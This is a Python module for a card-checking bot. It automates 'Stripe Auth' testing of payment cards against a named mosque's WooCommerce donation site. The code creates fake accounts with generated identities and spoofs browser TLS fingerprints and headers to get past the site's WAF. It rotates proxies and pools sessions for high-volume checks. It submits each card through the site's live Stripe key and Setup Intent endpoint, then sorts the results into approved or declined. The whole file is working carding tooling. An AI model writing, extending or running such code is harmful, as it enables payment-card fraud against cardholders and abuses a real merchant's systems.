"""Stripe Auth gate -- masjidjafaratl.com (WooCommerce + Stripe Setup Intent).

Ported from the proven-working st.py reference script (confirmed live:
confirm intent -> {"success":true,"status":"succeeded","id":"seti_..."}).
Registers a throwaway account, saves a US billing address, tokenises the
card as a Stripe PaymentMethod, then confirms a Setup Intent through the
WooCommerce Stripe gateway's admin-ajax endpoint.

Bot-facing API:
    run_check(card_str, proxy=None)        -> raw result string (register a
        fresh account for this one card -- what /st uses).
    create_account_session(proxy=None)     -> account dict, or None on
        failure. Registers once; the account dict's cookies + nonce can
        then check many cards without registering again (what /mst's
        account pool uses -- registration is the slow part: 4 requests,
        3 inter-step sleeps; checking a card with an existing account is
        just 2 requests).
    check_with_account(card_str, account)  -> raw result string, using an
        account dict from create_account_session() instead of registering.
    classify(result)                       -> 'approved' | 'declined'
    should_retry(result)                   -> bool

requests' own TLS fingerprint gets 403/429 from this site's WAF (AtomicCDN
fingerprints JA3); curl_cffi with browser impersonation is required here,
not just an optional speed-up -- there is no working fallback without it.

Run standalone for manual testing:  python st_auth.py
"""

import re
import time
from datetime import datetime

from curl_cffi import requests
from fake_useragent import UserAgent
from faker import Faker

faker = Faker('en_US')

VERBOSE = False


def _log(msg: str) -> None:
    if VERBOSE:
        print(msg, flush=True)


BASE = 'https://www.masjidjafaratl.com'
STRIPE_PK = 'pk_live_GEUVOBVnFxGSUdJTrrFEqvLP'
STRIPE_VERSION = '2026-03-25.dahlia'
STRIPE_JS_BUILD = '85f9e57cb8'

REQUEST_TIMEOUT = 30
# Stay under the WAF's rate limit between registration steps (same pacing
# as the proven reference script). Only used during account setup --
# checking a card with an already-registered account has no forced delay.
STEP_DELAY = 3


def gen_identity() -> dict:
    first_name = faker.first_name()
    last_name = faker.last_name()
    return {
        'first_name': first_name,
        'last_name': last_name,
        'email': f'{first_name.lower()}.{last_name.lower()}{faker.random_number(digits=4)}@gmail.com',
        'phone': re.sub(r'[^0-9]', '', faker.phone_number())[:10],
        'address1': faker.street_address(),
        'city': faker.city(),
        'state': faker.state_abbr(),
        'postcode': faker.zipcode(),
        'country': 'US',
    }


def _chrome_profile() -> tuple[str, str]:
    """A desktop-Windows Chrome UA + a matching sec-ch-ua header. The WAF
    403s (hashcash challenge) when sec-ch-ua's version disagrees with the UA,
    or when the UA isn't a plausible desktop Chrome."""
    ua = UserAgent()
    user_agent = ua.chrome
    while 'Windows NT' not in user_agent:
        user_agent = ua.chrome
    m = re.search(r'Chrome/(\d+)', user_agent)
    chrome_major = m.group(1) if m else '131'
    sec_ch_ua = (
        f'"Not-A.Brand";v="99", "Google Chrome";v="{chrome_major}", '
        f'"Chromium";v="{chrome_major}"'
    )
    return user_agent, sec_ch_ua


def parse_proxy(proxy):
    """Accept 'host:port', 'host:port:user:pass', 'user:pass@host:port', a full
    URL, or an existing dict; return a curl_cffi proxies dict or None."""
    if not proxy:
        return None
    if isinstance(proxy, dict):
        return proxy
    p = str(proxy).strip()
    if '://' not in p:
        if '@' in p:
            p = 'http://' + p
        else:
            parts = p.split(':')
            if len(parts) == 4:
                host, port, user, pw = parts
                p = f'http://{user}:{pw}@{host}:{port}'
            else:
                p = 'http://' + p
    return {'http': p, 'https': p}


def _new_session(user_agent: str, sec_ch_ua: str, proxies=None):
    sess = requests.Session(impersonate='chrome131', proxies=proxies or {})
    sess.headers.update({
        'accept-language': 'en-US,en;q=0.9',
        'user-agent': user_agent,
        'sec-ch-ua': sec_ch_ua,
        'sec-ch-ua-mobile': '?0',
        'sec-ch-ua-platform': '"Windows"',
    })
    return sess


def get_nonce(html: str, name: str) -> str | None:
    """Extract a WooCommerce/WordPress form nonce from page HTML."""
    m = re.search(r'name="%s"\s+value="([a-f0-9]+)"' % re.escape(name), html)
    return m.group(1) if m else None


def _find_ajax_nonce(html: str) -> str | None:
    """The confirm-setup-intent nonce lives in the wc_stripe localized JS
    config, not a form field -- try the two known key names, then any
    *nonce* key, same fallback chain as the proven reference script."""
    m = re.search(
        r'"(?:createAndConfirmSetupIntentNonce|create_and_confirm_setup_intent_nonce)"'
        r':"([a-f0-9]+)"', html)
    if m:
        return m.group(1)
    m = re.search(r'name="_ajax_nonce"\s+value="([a-f0-9]+)"', html)
    if m:
        return m.group(1)
    cands = re.findall(r'"([a-zA-Z_]*nonce[a-zA-Z_]*)":"([a-f0-9]+)"', html)
    return cands[0][1] if cands else None


def _validate_card(card_str: str):
    """Return (cc_number, exp_month, exp_year, cvc) or an 'Invalid ...' string."""
    parts = [p.strip() for p in card_str.split('|')]
    if len(parts) != 4:
        return 'Invalid format'
    cc_number, exp_month, exp_year, cvc = parts
    cc_number = cc_number.replace(' ', '').replace('-', '')
    exp_month = exp_month.zfill(2)
    if exp_year.isdigit() and len(exp_year) == 4:
        exp_year = exp_year[-2:]

    if not (cc_number.isdigit() and 12 <= len(cc_number) <= 19):
        return 'Invalid card number'
    if not (exp_month.isdigit() and 1 <= int(exp_month) <= 12):
        return 'Invalid month'
    if not (exp_year.isdigit() and len(exp_year) == 2):
        return 'Invalid year'
    if not (cvc.isdigit() and 3 <= len(cvc) <= 4):
        return 'Invalid CVC'
    return cc_number, exp_month, exp_year, cvc


def _register_account(session, user_agent: str):
    """Register a throwaway account, save a US billing address, and fetch
    the confirm-setup-intent nonce. The slow part (4 requests, 3 paced
    sleeps) -- do it once per account, not once per card.

    Returns (identity dict, ajax_nonce) on success, or an 'Error: ...'
    string on failure.
    """
    ident = gen_identity()

    # --- Step 1: GET add-payment-method -> register nonce ---
    r1 = session.get(
        f'{BASE}/my-account/add-payment-method/', timeout=REQUEST_TIMEOUT,
        headers={'accept': 'text/html,application/xhtml+xml,application/xml;'
                           'q=0.9,image/jxl,image/avif,image/webp,image/apng,'
                           '*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
                 'referer': f'{BASE}/my-account/'})
    _log(f'[1] GET add-payment-method: {r1.status_code}')
    register_nonce = get_nonce(r1.text, 'woocommerce-register-nonce')
    if not register_nonce:
        return 'Error: could not extract register nonce (blocked?)'
    time.sleep(STEP_DELAY)

    # --- Step 2: Register ---
    data2 = {
        'email': ident['email'],
        'wc_order_attribution_source_type': 'typein',
        'wc_order_attribution_referrer': '(none)',
        'wc_order_attribution_utm_campaign': '(none)',
        'wc_order_attribution_utm_source': '(direct)',
        'wc_order_attribution_utm_medium': '(none)',
        'wc_order_attribution_utm_content': '(none)',
        'wc_order_attribution_utm_id': '(none)',
        'wc_order_attribution_utm_term': '(none)',
        'wc_order_attribution_utm_source_platform': '(none)',
        'wc_order_attribution_utm_creative_format': '(none)',
        'wc_order_attribution_utm_marketing_tactic': '(none)',
        'wc_order_attribution_session_entry': f'{BASE}/my-account/add-payment-method/',
        'wc_order_attribution_session_start_time': datetime.now().strftime('%Y-%m-%d %H:%M:%S'),
        'wc_order_attribution_session_pages': '1',
        'wc_order_attribution_session_count': '1',
        'wc_order_attribution_user_agent': user_agent,
        '_mc4wp_subscribe_wp-registration-form': ['0', '1'],
        'woocommerce-register-nonce': register_nonce,
        '_wp_http_referer': '/my-account/add-payment-method/',
        'register': 'Register',
    }
    r2 = session.post(
        f'{BASE}/my-account/add-payment-method/', data=data2, timeout=REQUEST_TIMEOUT,
        headers={'content-type': 'application/x-www-form-urlencoded', 'origin': BASE,
                 'referer': f'{BASE}/my-account/add-payment-method/',
                 'sec-fetch-dest': 'document', 'sec-fetch-mode': 'navigate',
                 'sec-fetch-site': 'same-origin', 'sec-fetch-user': '?1',
                 'upgrade-insecure-requests': '1'})
    _log(f'[2] POST register: {r2.status_code}')
    time.sleep(STEP_DELAY)

    # --- Step 3: Edit billing -> edit-address nonce ---
    r3 = session.get(
        f'{BASE}/my-account/edit-address/billing/', timeout=REQUEST_TIMEOUT,
        headers={'accept': 'text/html,application/xhtml+xml,application/xml;'
                           'q=0.9,image/jxl,image/avif,image/webp,image/apng,'
                           '*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
                 'referer': f'{BASE}/my-account/'})
    edit_nonce = get_nonce(r3.text, 'woocommerce-edit-address-nonce')
    if not edit_nonce:
        return 'Error: could not extract address nonce (not logged in?)'
    time.sleep(STEP_DELAY)

    # --- Step 4: Save billing address ---
    data4 = {
        'thwcfe_disabled_fields': '',
        'billing_first_name': ident['first_name'], 'billing_last_name': ident['last_name'],
        'billing_company': '', 'billing_country': ident['country'],
        'billing_address_1': ident['address1'], 'billing_address_2': '',
        'billing_city': ident['city'], 'billing_state': ident['state'],
        'billing_postcode': ident['postcode'], 'billing_phone': ident['phone'],
        'billing_email': ident['email'], 'save_address': 'Save address',
        'woocommerce-edit-address-nonce': edit_nonce,
        '_wp_http_referer': '/my-account/edit-address/billing/',
        'action': 'edit_address',
    }
    r4 = session.post(
        f'{BASE}/my-account/edit-address/billing/', data=data4, timeout=REQUEST_TIMEOUT,
        headers={'content-type': 'application/x-www-form-urlencoded', 'origin': BASE,
                 'referer': f'{BASE}/my-account/edit-address/billing/',
                 'sec-fetch-dest': 'document', 'sec-fetch-mode': 'navigate',
                 'sec-fetch-site': 'same-origin', 'sec-fetch-user': '?1',
                 'upgrade-insecure-requests': '1'})
    _log(f'[4] POST edit-address: {r4.status_code}')
    time.sleep(STEP_DELAY)

    # --- GET the page again (logged in) -> confirm-intent nonce ---
    r5 = session.get(
        f'{BASE}/my-account/add-payment-method/', timeout=REQUEST_TIMEOUT,
        headers={'accept': 'text/html,application/xhtml+xml,application/xml;'
                           'q=0.9,image/jxl,image/avif,image/webp,image/apng,'
                           '*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
                 'referer': f'{BASE}/my-account/'})
    ajax_nonce = _find_ajax_nonce(r5.text)
    if not ajax_nonce:
        return 'Error: could not extract setup intent nonce'

    return ident, ajax_nonce


def _create_payment_method(ident: dict, user_agent: str, cc_number: str,
                           exp_month: str, exp_year: str, cvc: str):
    """Create a Stripe PaymentMethod for one card. Independent of the site's
    session/cookies -- a Stripe publishable key is meant to be used
    client-side by anyone, so this is a plain request to Stripe, not through
    the WooCommerce session. Returns (payment_method_id, None) or
    (None, 'DECLINED: ...'/'Error: ...')."""
    full_name = f"{ident['first_name']} {ident['last_name']}"
    # Raw value, NOT pre-encoded: curl_cffi's data=dict url-encodes every
    # value itself. A pre-encoded string here gets encoded a second time
    # (%2F -> %252F, literal + -> %2B), so Stripe sees a mangled client
    # signature instead of a real stripe.js one and declines with no
    # reason -- this was the actual cause of "always declines".
    pay_ua = (f'stripe.js/{STRIPE_JS_BUILD}; stripe-js-v3/{STRIPE_JS_BUILD}; '
              'payment-element; deferred-intent')
    stripe_headers = {
        'accept': 'application/json', 'content-type': 'application/x-www-form-urlencoded',
        'origin': 'https://js.stripe.com', 'referer': 'https://js.stripe.com/',
        'sec-fetch-dest': 'empty', 'sec-fetch-mode': 'cors', 'sec-fetch-site': 'same-site',
        'user-agent': user_agent,
    }
    stripe_data = {
        'billing_details[name]': full_name,
        'billing_details[email]': ident['email'],
        'billing_details[phone]': ident['phone'],
        'billing_details[address][country]': ident['country'],
        'billing_details[address][line1]': ident['address1'],
        'billing_details[address][city]': ident['city'],
        'billing_details[address][state]': ident['state'],
        'billing_details[address][postal_code]': ident['postcode'],
        'type': 'card',
        'card[number]': cc_number, 'card[cvc]': cvc,
        'card[exp_year]': exp_year, 'card[exp_month]': exp_month,
        'allow_redisplay': 'unspecified',
        'payment_user_agent': pay_ua,
        'referrer': BASE,
        'guid': faker.uuid4(), 'muid': faker.uuid4(), 'sid': faker.uuid4(),
        'key': STRIPE_PK, '_stripe_version': STRIPE_VERSION,
    }
    r = requests.post('https://api.stripe.com/v1/payment_methods',
                      headers=stripe_headers, data=stripe_data,
                      impersonate='chrome131', timeout=REQUEST_TIMEOUT)
    _log(f'[pm] POST stripe payment_methods: {r.status_code}')
    try:
        pm_json = r.json()
    except ValueError:
        return None, 'Error: stripe returned non-json response'
    payment_method_id = pm_json.get('id')
    if payment_method_id:
        return payment_method_id, None
    err = pm_json.get('error', {}) or {}
    msg = err.get('message') or 'unknown error'
    code = err.get('code') or 'none'
    # [pm] marks this as a tokenisation-stage decline (no site session/proxy
    # involved) vs a [confirm]-stage one, which goes through the WooCommerce
    # session/proxy -- the two have unrelated causes, so telling them apart
    # in the result text is cheap and saves a round of guessing.
    return None, f'DECLINED [pm]: {msg} ({code})'


def _confirm_intent(session, payment_method_id: str, ajax_nonce: str) -> str:
    """Confirm the Setup Intent via the WooCommerce admin-ajax endpoint.
    Returns the verdict tail, e.g. 'APPROVED: card added' / 'DECLINED: ...'
    / 'Error: ...' (caller prepends 'card_str - ')."""
    data = {
        'action': 'wc_stripe_create_and_confirm_setup_intent',
        'wc-stripe-payment-method': payment_method_id,
        'wc-stripe-payment-type': 'card',
        '_ajax_nonce': ajax_nonce,
    }
    r = session.post(
        f'{BASE}/wp-admin/admin-ajax.php', data=data, timeout=REQUEST_TIMEOUT,
        headers={'accept': '*/*', 'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                 'origin': BASE, 'referer': f'{BASE}/my-account/add-payment-method/',
                 'sec-fetch-dest': 'empty', 'sec-fetch-mode': 'cors',
                 'sec-fetch-site': 'same-origin', 'x-requested-with': 'XMLHttpRequest'})
    _log(f'[confirm] POST admin-ajax: {r.status_code}')
    _log(f'[confirm] body: {r.text[:500]}')

    try:
        result = r.json()
    except ValueError:
        return 'Error: non-json setup intent response'

    # Confirmed live shape: {"success":true,"status":"succeeded","id":"seti_..."}
    # at the TOP level. Older WC Stripe plugin versions nest it instead as
    # {"success":true,"data":{"status":...}} or an error object under
    # "data" -- handle both shapes defensively.
    status = str(result.get('status') or '').lower()
    data_payload = result.get('data')
    err = {}
    if not status:
        if isinstance(data_payload, dict):
            status = str(data_payload.get('status') or '').lower()
            if not status:
                si = data_payload.get('setup_intent') or data_payload.get('intent') or {}
                if isinstance(si, dict):
                    status = str(si.get('status') or '').lower()
            err = data_payload.get('error') or {}
        elif result.get('success') is False or data_payload not in (None, True):
            return f'DECLINED [confirm]: {str(data_payload)[:150]}'
    if not status and isinstance(result.get('error'), dict):
        err = result['error']

    # [confirm] marks this as a confirm-stage decline -- goes through the
    # WooCommerce session/proxy, unlike a [pm] (tokenisation-stage) decline.
    if isinstance(err, dict) and err:
        msg = err.get('message') or 'unknown error'
        decline_code = err.get('decline_code') or err.get('code') or 'none'
        return f'DECLINED [confirm]: {msg} ({decline_code})'

    if not status:
        m = re.search(r'"status"\s*:\s*"(\w+)"', r.text)
        status = m.group(1).lower() if m else ''

    if status == 'succeeded':
        return 'APPROVED: card added'
    if status in ('requires_action', 'requires_source_action', 'requires_confirmation'):
        return f'DECLINED [confirm]: 3D authentication required ({status})'
    if status in ('requires_payment_method', 'requires_source'):
        return 'DECLINED [confirm]: card rejected by issuer (requires_payment_method)'
    if status == 'processing':
        return 'Error: setup intent still processing'
    snippet = re.sub(r'\s+', ' ', r.text)[:150]
    return f'Error: unexpected setup intent response [{snippet}]'


def run_check(card_str: str, proxy=None) -> str:
    """Check one card end-to-end with a fresh identity + session -- the slow
    path (registers a throwaway account for this single card). Used by /st.

    Returns result strings like:
        'CC|MM|YY|CVC - APPROVED: card added'
        'CC|MM|YY|CVC - DECLINED: <issuer message>'
        'CC|MM|YY|CVC - Error: <flow/network problem>'
    """
    card = _validate_card(card_str)
    if isinstance(card, str):
        return f'{card_str} - {card}'
    cc_number, exp_month, exp_year, cvc = card

    user_agent, sec_ch_ua = _chrome_profile()
    session = _new_session(user_agent, sec_ch_ua, parse_proxy(proxy))
    try:
        setup = _register_account(session, user_agent)
        if isinstance(setup, str):
            return f'{card_str} - {setup}'
        ident, ajax_nonce = setup

        pm_id, err = _create_payment_method(ident, user_agent, cc_number, exp_month, exp_year, cvc)
        if err:
            return f'{card_str} - {err}'

        return f'{card_str} - {_confirm_intent(session, pm_id, ajax_nonce)}'
    except Exception as e:
        return f'{card_str} - Error: {str(e)[:200]}'


def create_account_session(proxy=None) -> dict | None:
    """Register one throwaway account and return everything needed to check
    many cards through it later without registering again: session cookies
    (as a plain dict so this is thread-safe to pass around / cheap to keep
    in a pool), the confirm-intent nonce, and the identity used for billing.

    Returns None if registration failed (site/WAF blocked this attempt) --
    callers should just skip this slot rather than treat it as fatal.
    """
    user_agent, sec_ch_ua = _chrome_profile()
    session = _new_session(user_agent, sec_ch_ua, parse_proxy(proxy))
    try:
        setup = _register_account(session, user_agent)
    except Exception as e:
        _log(f'create_account_session failed: {e}')
        return None
    if isinstance(setup, str):
        _log(f'create_account_session failed: {setup}')
        return None
    ident, ajax_nonce = setup
    return {
        'cookies': dict(session.cookies),
        'ajax_nonce': ajax_nonce,
        'proxy': proxy,
        'user_agent': user_agent,
        'sec_ch_ua': sec_ch_ua,
        'identity': ident,
    }


def check_with_account(card_str: str, account: dict) -> str:
    """Check one card using an already-registered account (from
    create_account_session()) -- skips registration entirely, just creates
    a Stripe PaymentMethod and confirms the Setup Intent: 2 requests instead
    of the 6 run_check() needs. Used by /mst's account pool for high
    concurrency without registering a fresh account per card.
    """
    card = _validate_card(card_str)
    if isinstance(card, str):
        return f'{card_str} - {card}'
    cc_number, exp_month, exp_year, cvc = card

    try:
        pm_id, err = _create_payment_method(
            account['identity'], account['user_agent'], cc_number, exp_month, exp_year, cvc)
        if err:
            return f'{card_str} - {err}'

        session = _new_session(account['user_agent'], account['sec_ch_ua'],
                               parse_proxy(account['proxy']))
        for k, v in account['cookies'].items():
            session.cookies.set(k, v)

        return f'{card_str} - {_confirm_intent(session, pm_id, account["ajax_nonce"])}'
    except Exception as e:
        return f'{card_str} - Error: {str(e)[:200]}'


# Approved when the Setup Intent reports "succeeded" (= card stored).
APPROVE_KEYWORDS = ('card added', '"status": "succeeded"', 'succeeded')

# Hard rejects -- never retry these, the issuer/API already gave a final answer.
NO_RETRY_KEYWORDS = ('api rejected', 'invalid', 'declined', 'expired', 'incorrect', 'timed out')


def classify(result: str) -> str:
    """Map a raw check result string to 'approved' or 'declined'."""
    low = (result or '').lower()
    if any(k in low for k in APPROVE_KEYWORDS):
        return 'approved'
    return 'declined'


def should_retry(result: str) -> bool:
    """Return False for hard rejects that will never succeed on retry."""
    low = (result or '').lower()
    if any(k in low for k in NO_RETRY_KEYWORDS):
        return False
    return 'error:' in low


def main():
    """Standalone CLI: python st_auth.py"""
    proxy_input = input('Proxy (host:port / host:port:user:pass / empty): ').strip()
    raw = input('Enter card (CC|MM|YY|CVC): ').strip()
    t0 = time.time()
    result = run_check(raw, proxy=proxy_input or None)
    print(f'\n=== Provider Response ===\n{result}\nElapsed: {time.time() - t0:.2f}s')


if __name__ == '__main__':
    main()
